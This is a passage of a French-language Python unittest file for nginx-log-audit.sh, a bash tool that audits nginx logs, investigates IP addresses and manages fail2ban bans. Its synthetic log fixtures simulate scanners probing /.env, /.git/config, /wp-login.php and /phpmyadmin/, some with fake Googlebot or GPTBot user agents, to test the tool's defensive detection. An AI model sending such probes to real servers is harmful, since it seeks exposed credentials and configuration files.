"""nginx-log-audit.sh — un test par bug trouvé en session (non-régression), plus les comportements clés."""
# Environnement de ces tests, lu par run-all.sh : commun (tous les serveurs), odoo ou bbb.
ENVIRONNEMENT = "commun"   # tous les serveurs (Odoo et BigBlueButton)
import fcntl
import gzip
import json
import os
import time
import re
import subprocess
import unittest
import tempfile

from helpers import EnvTest

CHROME = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36"


def acc(ip, date, time, path, code=200, ua=CHROME):
    return f'{ip} - - [{date}:{time} -0400] "GET {path} HTTP/1.1" {code} 512 "-" "{ua}"\n'


def catchall(ip, date, path="/.env", ua="Mozilla/5.0"):
    return f'{ip} - [{date}:14:32:38 -0400] "GET {path} HTTP/1.1" 444 host="x" ua="{ua}"\n'


class ChkNginxLogs(EnvTest):
    def setUp(self):
        super().setUp()
        self.logs = os.path.dirname(self.path("nginx", "x"))
        self.prog = self.prepare("nginx-log-audit.sh", {"/var/log/nginx": self.logs, "/etc/iptables": self.path("etc-iptables", "x")[:-2]})
        for f in ("rencontres_linux_quebec_prod-error.log", "odoo-catchall-444.log"):
            open(os.path.join(self.logs, f), "a").close()
        self.access = os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log")
        open(self.access, "a").close()
        self.mock_exit("curl", 1)                                    # public IP unavailable by default
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift; case $o in -C) grep -qxF "$*" $F;; '
                              f'-I) echo "$*" >> $F;; -D) grep -vxF "$*" $F > $F.t; mv $F.t $F;; esac')
        self.mock("host", 'case "$1" in\n'
                          ' 11.22.62.38) echo "x pointer ec2-11-22-62-38.us-east-2.compute.amazonaws.com.";;\n'
                          ' 66.249.66.1) echo "x pointer crawl-66-249-66-1.googlebot.com.";;\n'
                          ' 11.55.161.77) echo "x pointer 77.161.55.11.bc.googleusercontent.com.";;\n'
                          ' 11.83.10.20) echo "x pointer ip20.ip-51-75-10.eu.";;\n'
                          ' *) exit 1;;\nesac')
        self.mock("getent", '[[ "$1" == ahosts && "$2" == crawl-66-249-66-1.googlebot.com ]] && '
                            'echo "66.249.66.1 STREAM x"; exit 0')
        self.env["NGINX_LOG_AUDIT_STATE_DIR"] = self.path("state", "x")[:-2]
        # 2.128: nftables is isolated from the host (the tests never load a real table nor read the host's /etc/nftables.conf)
        self.nft_conf = self.path("nft", "nftables.conf")
        os.makedirs(os.path.dirname(self.nft_conf), exist_ok=True)
        open(self.nft_conf, "w").write("# no include: nftables does not load the bans file\n")
        self.env["NGINX_LOG_AUDIT_NFT_CONF"] = self.nft_conf
        self.env["NGINX_LOG_AUDIT_NFT_BANS_FILE"] = self.path("nft", "rlq-bans.conf")
        self.mock("nft", "exit 0")

    def add(self, *lines):
        with open(self.access, "a") as f:
            f.writelines(lines)

    def report(self, *args, env_extra=None):
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--history-active", "--no-prompt", *args], env_extra)
        self.assertNotIn("ARRÊT INATTENDU", err, err)
        return rc, out, err

    def test_263_compare_24_heures_contre_24_precedentes(self):
        """2.63 --compare : la dernière journée contre la précédente (blocages, erreurs, IP), fichier écrit en mode 600, lecture seule."""
        maintenant = time.time()
        def ligne(ip, heure_epoch, code, chemin="/x"):
            date = time.strftime("%d/%b/%Y:%H:%M:%S %z", time.localtime(heure_epoch))
            return f'{ip} - - [{date}] "GET {chemin} HTTP/1.1" {code} 10 "-" "ua"\n'
        self.add(ligne("11.1.1.1", maintenant - 3600, 404),           # dernières 24 h : bloquée
                 ligne("11.1.1.1", maintenant - 7200, 404),           # dernières 24 h : bloquée
                 ligne("11.9.9.9", maintenant - 1800, 200, "/web"),   # dernières 24 h : normale
                 ligne("11.2.2.2", maintenant - 30 * 3600, 404),      # 24 h précédentes : bloquée
                 ligne("11.3.3.3", maintenant - 50 * 3600, 404))      # hors fenêtre : ignorée
        fichier = os.path.join(self.d, "comparaison.txt")
        rc, out, err = self.report("--compare", fichier)
        self.assertEqual(rc, 0, err)
        texte = open(fichier, encoding="utf-8").read()
        self.assertIn("Bloquées (403/404/405/429/444) : 2  (24 h précédentes : 1)", texte)
        self.assertIn("Requêtes         :        3  (24 h précédentes :        1)", texte)
        self.assertNotIn("11.3.3.3", texte, "une ligne hors des 48 heures n'est pas comptée")
        self.assertEqual(oct(os.stat(fichier).st_mode & 0o777), "0o600", "le rapport contient des adresses IP")
        self.assertNotIn("Rapport nginx", out, "le mode --compare ne lance pas le rapport complet")

    def ip_block(self, out, ip):
        """Bloc d'enquête de la section [10] (ou --investigate) pour une IP."""
        m = re.search(r"▶ " + re.escape(ip) + r" .*?(?=\n  ▶ |\n--- |\n=====|\Z)", out, re.S)
        return m.group(0) if m else ""

    # --- bugs found during the session ------------------------------------------------------------------------------------
    def test_report_err(self):
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--no-prompt", "--report-err"])
        self.assertIn("RAPPORT D'ERREURS (--report-err)", out)
        rapport = out[out.index("RAPPORT D'ERREURS"):]
        self.assertRegex(rapport, r"Programme : nginx-log-audit\.sh v2\.\d+\.\d{8}\.\d{6} — commande : nginx-log-audit\.sh prod --no-prompt\n")
        self.assertIn(f"code de sortie {rc}", rapport)
        self.assertIn("Bilan     : ", rapport)

    def test_error_log_refus_voulus_resumes_pas_listes_comme_erreurs(self):
        """2.17 : « access forbidden by rule » (accès restreint par IP) et « limiting requests » (limitation de débit) sont
        des refus VOULUS : résumés, jamais listés en jaune comme des erreurs ; une vraie erreur reste listée."""
        err = os.path.join(self.logs, "rencontres_linux_quebec_prod-error.log")
        regle = '2026/09/30 04:14:09 [error] 436452#436452: *{n} access forbidden by rule, client: {ip}, server: odoo-dev.x, request: "GET / HTTP/1.1", host: "x"\n'
        with open(err, "a") as f:
            f.writelines(regle.format(n=i, ip="11.160.68.185") for i in range(3))
            f.write(regle.format(n=9, ip="11.59.36.114"))
            f.write('2026/09/30 04:30:00 [error] 4#4: *3 limiting requests, excess: 20.5 by zone "perip", client: 203.0.113.9, server: x, request: "GET /web HTTP/1.1", host: "x"\n')
        rc, out, e = self.run_cmd(["bash", self.prog, "prod", "--no-prompt"])
        s7 = out[out.index("--- [7]"):out.index("--- [8]")]
        self.assertIn("RIEN", s7)
        self.assertIn("4 refus par règle d'accès (access forbidden by rule) — attendu : accès restreint par IP ; clients les plus actifs : 11.160.68.185 (3), 11.59.36.114 (1)", s7)
        self.assertIn("1 requêtes freinées par la limitation de débit (voir [429])", s7)
        self.assertNotIn("access forbidden by rule, client", s7)                 # never listed as errors
        with open(err, "a") as f:
            f.write('2026/09/30 05:00:00 [error] 4#4: *7 open() "/srv/x" failed (13: Permission denied), client: 1.2.3.4, server: x, request: "GET /x HTTP/1.1"\n')
        rc, out, e = self.run_cmd(["bash", self.prog, "prod", "--no-prompt"])
        s7 = out[out.index("--- [7]"):out.index("--- [8]")]
        self.assertIn("Permission denied", s7)                                   # une vraie erreur reste visible
        self.assertNotIn("RIEN", s7)

    def test_sigpipe_ip_tres_active_fail2ban_details(self):
        """1.27 : arrêt en code 141 sur une IP à 770 requêtes (plus de 64 Ko dans un tube)."""
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.writelines(catchall("11.89.160.73", "25/Sep/2026", f"/.env{i}") for i in range(770))
        self.mock("fail2ban-client", f'case "$2" in "") echo \'`- Jail list:\tnginx-catchall\';; '
                                     f'*) echo "|- Banned IP list:\t11.89.160.73"; '
                                     f'echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; esac')
        rc, out, err = self.report("--fail2ban", "--details")
        self.assertEqual(rc, 0, err)
        self.assertIn("770 requêtes au total", out)
        self.assertIn("RÉSUMÉ", out)

    def test_champs_alignes_meme_si_champ_vide(self):
        """1.24 : IFS=tab fusionnait les champs vides — « Codes HTTP : 24x curl/8.5.0 »."""
        for p in ("/.env", "/.git/HEAD", "/wp-login.php", "/phpmyadmin/", "/config.php"):
            self.add(*(acc("11.83.10.20", "25/Sep/2026", f"07:12:1{k}", f"{p}?x={k}", 403, "curl/8.5.0") for k in range(4)))
        _, out, _ = self.report()
        bloc = self.ip_block(out, "11.83.10.20")
        codes = re.search(r"Codes HTTP : (.*)", bloc).group(1)
        self.assertIn("403", codes)
        self.assertNotIn("curl", codes)
        self.assertIn("Serveur loué", bloc)                            # OVH reverse DNS recognized (pattern added in 1.24)

    def test_motifs_awk_non_degrades(self):
        """1.25 : motifs passés par « awk -v », dégradés par gawk (« \\.env » devenait « .env »)."""
        self.add(*(acc("198.51.100.9", "25/Sep/2026", f"07:50:0{k}", f"/xenv{k}", 404, "python-requests/2.32") for k in range(9)))
        _, out, _ = self.report()
        bloc = self.ip_block(out, "198.51.100.9")
        self.assertIn("Recherche de fichiers sensibles : 0", bloc, "« /xenv » compté à tort comme recherche de « .env »")

    def test_ip_protegees_jamais_proposees(self):
        """1.25 : 127.0.0.1 (app-health-check.py --target local) proposé au bannissement en DEV."""
        pages = ["/", "/robots.txt", "/sitemap.xml", "/web/login", "/event", "/shop", "/blog", "/contactus", "/x?y=1"]
        self.add(*(acc("127.0.0.1", "25/Sep/2026", f"07:24:5{i}", p) for i, p in enumerate(pages)))
        self.add(acc("127.0.0.1", "25/Sep/2026", "07:24:59", "/", 403, "curl/8.14.1"))
        _, out, _ = self.report()
        self.assertNotIn("▶ 127.0.0.1", out)
        rc, _, err = self.run_cmd(["bash", self.prog, "--ban", "127.0.0.1", "--yes"])
        self.assertEqual(rc, 1)
        self.assertIn("REFUSÉ", err)

    def test_moteur_verifie_jamais_propose_faux_moteur_signale(self):
        pages = [f"/page{i}" for i in range(10)]
        self.add(*(acc("66.249.66.1", "25/Sep/2026", f"07:10:0{i}", p, 200,
                       "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)") for i, p in enumerate(pages)))
        self.add(acc("11.55.161.77", "25/Sep/2026", "07:11:00", "/.env", 404, "Mozilla/5.0 (compatible; Googlebot/2.1)"),
                 acc("11.55.161.77", "25/Sep/2026", "07:11:01", "/.git/config", 404, "Mozilla/5.0 (compatible; GPTBot/1.1)"),
                 acc("11.55.161.77", "25/Sep/2026", "07:11:02", "/x.bak", 404, "Mozilla/5.0 (compatible; ChatGPT-User/1.0)"))
        _, vrai, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "66.249.66.1", "--no-prompt"])
        self.assertIn("Moteur de recherche VÉRIFIÉ", vrai)
        self.assertNotIn("bannissement recommandé", vrai)
        _, faux, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.55.161.77", "--no-prompt"])
        self.assertIn("Faux moteur de recherche : se dit robot de Google", faux)   # 1.26 : ne cite que les moteurs

    def test_section9_nat_ignore_multi_organisations_signale(self):
        """1.22 : un NAT (plusieurs navigateurs) n'est pas une usurpation ; plusieurs ORGANISATIONS de robots, si."""
        for ua in ("Mozilla/5.0 (Windows NT 10.0) Firefox/140.0", "Mozilla/5.0 (Macintosh) Safari/605.1.15",
                   "Mozilla/5.0 (X11; Linux x86_64) Chrome/140.0", "Mozilla/5.0 (iPhone) Mobile Safari/604.1"):
            self.add(acc("11.123.0.10", "25/Sep/2026", "08:00:00", "/", 200, ua))
        for ua in ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                   "Mozilla/5.0 (compatible; GPTBot/1.1; +https://openai.com/gptbot)",
                   "Mozilla/5.0 (compatible; PerplexityBot/1.0; +https://perplexity.ai/perplexitybot)"):
            self.add(acc("11.55.161.77", "25/Sep/2026", "08:00:01", "/", 200, ua))
        _, out, _ = self.report()
        s9 = out[out.index("--- [9]"):out.index("--- [10]")]
        self.assertIn("11.55.161.77", s9)
        self.assertNotIn("11.123.0.10", s9)

    def test_section11_requetes_dynamiques_en_parallele(self):
        """2.29 : 6 requêtes dynamiques dans la même seconde AVEC erreurs -> signalé (information seulement) ; sans erreur (plusieurs personnes derrière une même
        adresse), statiques, adresse protégée ou lieu connu (université) -> RIEN."""
        self.lieux("203.0.113.80/32   # ETS - Université   [partagée]\n")
        for sec in ("09:00:01", "09:00:02", "09:00:03"):
            self.add(*(acc("203.0.113.50", "25/Sep/2026", sec, f"/event/{i}/track", 500 if i == 0 else 200) for i in range(6)))
        for sec in ("09:00:01", "09:00:02", "09:00:03", "09:00:04"):
            self.add(*(acc("203.0.113.90", "25/Sep/2026", sec, f"/survey/{i}/submit") for i in range(9)))             # beaucoup de monde, aucune erreur : normal
            self.add(*(acc("203.0.113.80", "25/Sep/2026", sec, f"/event/{i}/register", 500) for i in range(6)))       # known place: ignored
        self.add(*(acc("203.0.113.60", "25/Sep/2026", "09:01:00", f"/web/assets/{i}/a.js", 500) for i in range(12)))     # statiques : exclus
        self.add(*(acc("127.0.0.1", "25/Sep/2026", "09:03:00", f"/p{i}", 500) for i in range(6)))
        _, out, _ = self.report()
        s11 = out[out.index("--- [11]"):]
        s11 = s11[:s11.index("\n\n")] if "\n\n" in s11 else s11
        self.assertIn("203.0.113.50 : 3 secondes", s11)
        self.assertIn("dont 3 en erreur 5xx/429", s11)
        self.assertIn("aucun bannissement proposé", s11)
        for autre in ("203.0.113.90", "203.0.113.80", "203.0.113.60", "127.0.0.1"):
            self.assertNotIn(autre, s11)
        _, out2, _ = self.report("--parallel-threshold", "7")
        self.assertIn("RIEN", out2[out2.index("--- [11]"):])

    def test_recidiviste_sur_rotation_gz_une_seule_fois(self):
        """1.28 : IP bannie active sur plusieurs jours (dont une rotation .gz), bannie par deux jails."""
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.write(catchall("11.89.160.73", "25/Sep/2026"))
        with open(os.path.join(self.logs, "odoo-catchall-444.log.1"), "w") as f:
            f.write(catchall("11.89.160.73", "18/Sep/2026"))
        with gzip.open(os.path.join(self.logs, "odoo-catchall-444.log.2.gz"), "wt") as f:
            f.write(catchall("11.89.160.73", "15/Sep/2026"))
        self.mock("fail2ban-client", f'case "$2" in "") echo \'`- Jail list:\tnginx-catchall, nginx-sensitive-files\';; '
                                     f'*) echo "|- Banned IP list:\t11.89.160.73"; '
                                     f'echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; esac')
        _, out, _ = self.report("--fail2ban")
        self.assertIn("actif sur 3 jours distincts (15/Sep, 18/Sep, 25/Sep)", out)
        recap = out[out.index("Récidivistes fail2ban à surveiller"):]
        self.assertEqual(recap.count("▶ 11.89.160.73"), 1, "doublon dans le récapitulatif")

    def test_fail2ban_progression_un_fichier_a_la_fois_sans_relecture(self):
        """2.20 : « nginx-log-audit.sh --fail2ban --verbose » semblait gelé — aucune ligne pendant la lecture des journaux
        compressés, relus pour CHAQUE jail (même ceux sans IP bannie). Maintenant : un fichier à la fois, avec le temps
        écoulé ; un jail sans IP bannie ne lit rien ; un fichier surveillé par deux jails n'est lu qu'une fois."""
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.write(catchall("11.89.160.73", "25/Sep/2026"))
        with open(os.path.join(self.logs, "odoo-catchall-444.log.1"), "w") as f:
            f.write(catchall("11.89.160.73", "18/Sep/2026"))
        with gzip.open(os.path.join(self.logs, "odoo-catchall-444.log.2.gz"), "wt") as f:
            f.write(catchall("11.89.160.73", "15/Sep/2026"))
        fichier = f"{self.logs}/odoo-catchall-444.log"
        self.mock("fail2ban-client", f'case "$2" in "") echo \'`- Jail list:\tjail-a, jail-b, jail-c\';; '
                                     f'jail-c) echo "|- Banned IP list:"; echo \'`- File list:\t{self.logs}/autre.log\';; '
                                     f'*) echo "|- Banned IP list:\t11.89.160.73"; echo \'`- File list:\t{fichier}\';; esac')
        rc, out, err = self.report("--fail2ban", "--verbose", "--details")
        self.assertEqual(rc, 0, err)
        lignes = [re.sub(r"^\[\s*\d+ s\] ", "", l) for l in err.splitlines() if re.match(r"^\[\s*\d+ s\] ", l)]
        self.assertIn("Jail jail-a : 1 IP bannies ; lecture des journaux surveillés (1 fichiers et leurs rotations)", lignes)
        self.assertIn("Lecture du journal 1/3 : odoo-catchall-444.log (1 Ko)", lignes)
        self.assertIn("Lecture du journal 2/3 : odoo-catchall-444.log.1 (1 Ko)", lignes)
        self.assertTrue(any(l.startswith("Lecture du journal 3/3 : odoo-catchall-444.log.2.gz (1 Ko, compressé)") for l in lignes), lignes)
        self.assertEqual(sum(l.startswith("Lecture du journal 1/3") for l in lignes), 1, "journal relu pour le second jail")
        self.assertIn("Journal odoo-catchall-444.log déjà lu pour un autre jail : réutilisé", lignes)
        self.assertIn("Jail jail-a — IP 1/1 : 11.89.160.73 (DNS inverse, whois, requêtes dans les journaux)", lignes)
        self.assertFalse(any(l.startswith("Jail jail-c") for l in lignes), "un jail sans IP bannie ne doit rien lire")
        self.assertFalse(any("autre.log" in l for l in lignes))
        self.assertIn("Aucune IP actuellement bannie", out)
        self.assertIn("actif sur 3 jours distincts (15/Sep, 18/Sep, 25/Sep)", out)       # the result does not change
        # Without --verbose nor terminal (scheduled task, pipe): no progress line
        rc, out, err = self.report("--fail2ban")
        self.assertNotRegex(err, r"\[\s*\d+ s\]")

    def test_progression_un_point_par_journal_sans_details(self):
        """2.47 : sans --details, une seule ligne « Lecture des journaux » puis un point par journal lu,
        sans le détail de chaque fichier (le détail reste disponible avec --details)."""
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.write(catchall("11.89.160.73", "25/Sep/2026"))
        with open(os.path.join(self.logs, "odoo-catchall-444.log.1"), "w") as f:
            f.write(catchall("11.89.160.73", "18/Sep/2026"))
        with gzip.open(os.path.join(self.logs, "odoo-catchall-444.log.2.gz"), "wt") as f:
            f.write(catchall("11.89.160.73", "15/Sep/2026"))
        fichier = f"{self.logs}/odoo-catchall-444.log"
        self.mock("fail2ban-client", f'case "$2" in "") echo \'`- Jail list:\tjail-a\';; '
                                     f'*) echo "|- Banned IP list:\t11.89.160.73"; echo \'`- File list:\t{fichier}\';; esac')
        rc, out, err = self.report("--fail2ban", "--verbose")
        self.assertEqual(rc, 0, err)
        lignes = err.splitlines()
        self.assertTrue(any(re.fullmatch(r"\[\s*\d+ s\] Lecture des journaux", l) for l in lignes), lignes)
        self.assertFalse(any("Lecture du journal" in l for l in lignes), "détail par fichier affiché sans --details")
        self.assertIn(". . .", lignes, "un point par journal lu attendu")
        self.assertNotIn(". . . .", lignes)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_unban_low_score_leve_seulement_si_unban_check_recommande(self):
        """2.85 : --unban-recommended applique le verdict de --investigate (sous-processus : le même code, aucune logique propre).
        Une IP dont le verdict n'est pas LEVER LE BANNISSEMENT n'est JAMAIS levée ; l'autre l'est avec --yes.
        Une étape par adresse est affichée (erreur standard, terminal ou --verbose), et le score est celui de l'enquête."""
        garder = "11.89.160.73"      # 3 refus sur le site : indices d'hostilité, verdict « garder »
        lever = "11.89.160.80"       # 3 pages normales, sans rafale ni signe d'hostilité : verdict « lever »
        self.add(*(acc(garder, "25/Sep/2026", f"07:12:1{k}", f"{p}?x={k}", 403, "curl/8.5.0") for k, p in enumerate(["/.env", "/.git/config", "/wp-admin/"] * 2)))
        self.add(*(acc(lever, "25/Sep/2026", f"08:00:0{k}", f"/page-{k}", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0") for k in range(3)))
        self.mock("fail2ban-client", f'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     f'"status jail-a") echo "|- Banned IP list:\t{garder} {lever}"; echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; '
                                     f'"set jail-a") echo "$*" >> {self.d}/f2b-set.log;; '
                                     f'*) exit 0;; esac')
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-recommended", "--no-prompt", "--yes", "--verbose"])
        self.assertEqual(rc, 0, err)
        self.assertRegex(out, r"\s" + re.escape(garder) + r"\s+\d/7\s+(BANNIR|LAISSER À FAIL2BAN|GARDER LE BANNISSEMENT)\s+fail2ban:jail-a\n", out)
        self.assertRegex(out, r"\s" + re.escape(lever) + r"\s+\d/7\s+LEVER LE BANNISSEMENT\s+fail2ban:jail-a\n", out)
        self.assertNotRegex(out, r"\s\?/7\s", "every address has the score of its investigation")
        self.assertIn(f"Enquête 1/2 : {garder} (nginx-log-audit.sh --investigate)", err)       # a step is shown per address
        self.assertIn(f"Enquête 2/2 : {lever} (nginx-log-audit.sh --investigate)", err)
        with open(f"{self.d}/f2b-set.log") as f:
            levees = f.read()
        self.assertIn(f"unbanip {lever}", levees)
        self.assertNotIn(f"unbanip {garder}", levees, "une IP « garder » ne doit jamais être levée")
        # 2.81: the investigation of each address to lift is run and shown BEFORE the lift, and it confirms it
        self.assertIn("Enquêtes avant la levée", out)
        self.assertEqual(out.count("     Verdict : "), 2, "le bloc de l'enquête (résumé, puis résultat complet) n'est affiché que pour l'IP à lever")
        self.assertLess(out.index("Enquêtes avant la levée"), out.index("levée (jail"))
        self.assertNotIn("Commandes à lancer", out, "--unban-recommended agit lui-même : pas de commandes à copier")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_unban_low_score_question_stricte_o_ou_n(self):
        """2.87 : la question de levée n'a pas de réponse par défaut : une réponse autre que o/n est redemandée ; n laisse l'IP bannie ; o la lève et l'affiche."""
        lever = "11.89.160.80"
        self.add(*(acc(lever, "25/Sep/2026", f"08:00:0{k}", f"/page-{k}", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0") for k in range(3)))
        self.mock("fail2ban-client", f'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     f'"status jail-a") echo "|- Banned IP list:\t{lever}"; echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; '
                                     f'"set jail-a") echo "$*" >> {self.d}/f2b-set.log;; '
                                     f'*) exit 0;; esac')
        texte, _ = self.run_pty(["bash", self.prog, "prod", "--unban-recommended"],
                                [(b"[o/n]", b"peut-etre\r", 1.0), ("Réponse attendue".encode(), b"o\r", 1.0)], timeout=120)
        self.assertIn("Réponse attendue : o (oui) ou n (non).", texte)
        self.assertIn(f"Résultat complet de nginx-log-audit.sh --investigate {lever}", texte)          # 2.89: the whole investigation above the question
        self.assertIn("URL suspectes à l'origine du bannissement", texte)
        self.assertIn("aucune URL suspecte retrouvée", texte)          # 2.90: three normal pages, nothing suspicious to list
        self.assertIn(f"{lever} levée (jail jail-a)", texte)
        with open(f"{self.d}/f2b-set.log") as f:
            self.assertIn(f"unbanip {lever}", f.read())

    def test_unban_low_score_propose_le_bannissement_des_ip_a_bannir(self):
        """2.87 : une IP dont l'enquête dit BANNIR reçoit une question (jamais automatique) ; --yes ou sans terminal : seulement la commande --ban."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        bloc = src[src.index("# --- --unban-recommended :"):src.index("# --- --unban-expired")]
        self.assertIn('BAN_IPS+=("$ip")', bloc)
        self.assertIn('demander_oui_strict "Bannir durablement $ip', bloc)
        self.assertIn('relancer_action --ban "$ip" --yes', bloc)
        self.assertIn('if (( interactif )) && [[ "$ASSUME_YES" != "1" ]]', bloc)
        self.assertIn("nginx-log-audit.sh --ban $ip", bloc)
        self.assertNotIn('demander_oui "Débannir', bloc, "la question de levée est stricte")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_unban_low_score_lit_les_journaux_une_seule_fois(self):
        """2.88 : le journal d'Odoo (journalctl, 100 jours) est lu UNE fois pour toutes les adresses, pas une fois par enquête ;
        les enquêtes tournent en parallèle et le verdict reste celui de --investigate."""
        ips = ["11.89.160.80", "11.89.160.81", "11.89.160.82"]
        for i, ip in enumerate(ips):
            self.add(*(acc(ip, "25/Sep/2026", f"08:00:0{k}", f"/page-{k}", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0") for k in range(3)))
        self.mock("journalctl", f'echo "$*" >> {self.d}/journalctl.count; exit 0')
        self.mock("fail2ban-client", f'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     f'"status jail-a") echo "|- Banned IP list:\t{" ".join(ips)}"; echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; '
                                     f'*) exit 0;; esac')
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-recommended", "--no-prompt", "--verbose"])
        self.assertEqual(rc, 0, err)
        with open(f"{self.d}/journalctl.count") as f:
            lectures_logins = [l for l in f.read().splitlines() if "Login successful for" in l]
        self.assertEqual(len(lectures_logins), 1, "table des connexions Odoo lue une seule fois pour les 3 adresses")
        for ip in ips:
            self.assertRegex(out, r"\s" + re.escape(ip) + r"\s+\d/7\s+\S", out)
        self.assertIn("Lecture unique des journaux pour les 3 adresses", err)

    def test_protected_address_never_read_through_a_pipe_that_can_fail(self):
        """2.186: "prot=$(protected_ip_reason ... | head -1) || prot=''" lost the protection of an address when head ended first."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        self.assertNotRegex(src, r"protected_ip_reason [^\n]*\|[^\n|]*\) \|\| prot=")

    def test_investigate_batch_same_result_as_one_by_one(self):
        """2.186: --investigate with several addresses reads the journals and the site map once, and says the same as one address at a time."""
        ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36"
        ips = ["11.89.160.80", "11.89.160.81", "11.89.161.82", "11.89.160.8"]                    # 11.89.160.8 is a prefix of the first two
        self.add(*(acc(ips[0], "25/Sep/2026", f"08:00:0{k}", p, 403, ua % 120) for k, p in enumerate(["/.env", "/a/.env", "/.git/config", "/wp-login.php"])))
        self.add(*(acc(ips[1], "25/Sep/2026", f"08:00:0{k}", f"/page-{k}", 200, ua % 120) for k in range(3)),
                 *(acc(ips[2], "26/Sep/2026", f"09:00:0{k}", "/event?tags=1", 429, ua % 140) for k in range(3)),
                 acc(ips[3], "25/Sep/2026", "08:00:01", "/robots.txt", 200, ua % 120), acc("11.7.7.7", "25/Sep/2026", "08:00:02", "/x", 502, ua % 153))
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-error.log"), "a") as f:
            f.write(f'2026/09/26 09:00:01 [error] 1#1: *1 limiting requests, excess: 5 by zone "zone_x", client: {ips[2]}, server: s\n')
        self.mock("journalctl", f'echo "$*" >> {self.d}/journalctl.count; case "$*" in *"-u ssh.service"*) '
                                f'echo "2026-09-25T08:00:00-0400 h sshd[1]: Failed password for root from {ips[0]} port 22 ssh2";; esac; exit 0')

        def clues(out, ip):
            block = out[out.index(f" ENQUÊTE SUR {ip} "):]
            block = block[:block.index("SYNTHÈSE")] if "SYNTHÈSE" in block else block
            end = block.find(" ENQUÊTE SUR ", 20)
            return [l.rstrip() for l in (block[:end] if end > 0 else block).splitlines() if l.strip() and not l.startswith(("=====", "nginx-log-audit.sh v", "  Base des résultats"))]
        alone = {}
        for ip in ips:
            rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
            self.assertEqual(rc, 0, err)
            alone[ip] = clues(out, ip)
        self.assertTrue(any("Période d'activité : du 2026-09-25" in l for l in alone[ips[0]]), alone[ips[0]])
        self.assertTrue(any("zone_x" in l for l in alone[ips[2]]), alone[ips[2]])
        os.unlink(f"{self.d}/journalctl.count")
        resume = os.path.join(self.d, "resume")
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", *ips, ips[0], "--no-prompt"], {"INV_RESUME_FILE": resume})
        self.assertEqual(rc, 0, err)
        self.assertNotIn("ARRÊT INATTENDU", out + err)
        for ip in ips:
            self.assertEqual(clues(out, ip), alone[ip])
        self.assertIn("SYNTHÈSE DES 4 ADRESSES", out)
        with open(resume, encoding="utf-8") as f:
            self.assertEqual([l.split("|")[1] for l in f], ips, "one line per address for the caller")
        with open(f"{self.d}/journalctl.count") as f:
            calls = f.read().splitlines()
        for reading in ("-u ssh.service", "Login successful for", "Login failed for"):
            self.assertEqual(sum(reading in c for c in calls), 1, reading)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_unban_low_score_sans_ip_a_lever_sort_sans_erreur(self):
        """2.89 : aucune levée recommandée : code 0 et pas de « ARRÊT INATTENDU » (le piège de sortie rendait 123 quand kill échouait)."""
        garder = "11.89.160.73"
        self.add(*(acc(garder, "25/Sep/2026", f"07:12:1{k}", f"{p}?x={k}", 403, "curl/8.5.0") for k, p in enumerate(["/.env", "/.git/config", "/wp-admin/"] * 2)))
        self.mock("fail2ban-client", f'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     f'"status jail-a") echo "|- Banned IP list:\t{garder}"; echo \'`- File list:\t{self.logs}/odoo-catchall-444.log\';; *) exit 0;; esac')
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-recommended", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        self.assertNotIn("ARRÊT INATTENDU", err)

    def test_unban_low_score_liste_les_url_suspectes_de_l_origine_du_bannissement(self):
        """2.90 : avant chaque question, les URL suspectes (refus de nginx, pages sensibles du site, capteur catch-all) qui ont pu causer le bannissement."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        bloc = src[src.index("# --- --unban-recommended :"):src.index("# --- --unban-expired")]
        # 2.141: the URLs are shown by afficher_justification, with the reason of the investigation and the fail2ban traces.
        self.assertEqual(bloc.count('afficher_justification "$ip"'), 2, "avant la question de levée et avant la question de bannissement")
        self.assertEqual(bloc.count('URLS_OF["$ip"]=$(urls_suspectes_ip "$ip")'), 2)
        justif = src[src.index("afficher_justification() {"):src.index("lire_enquete() {")]
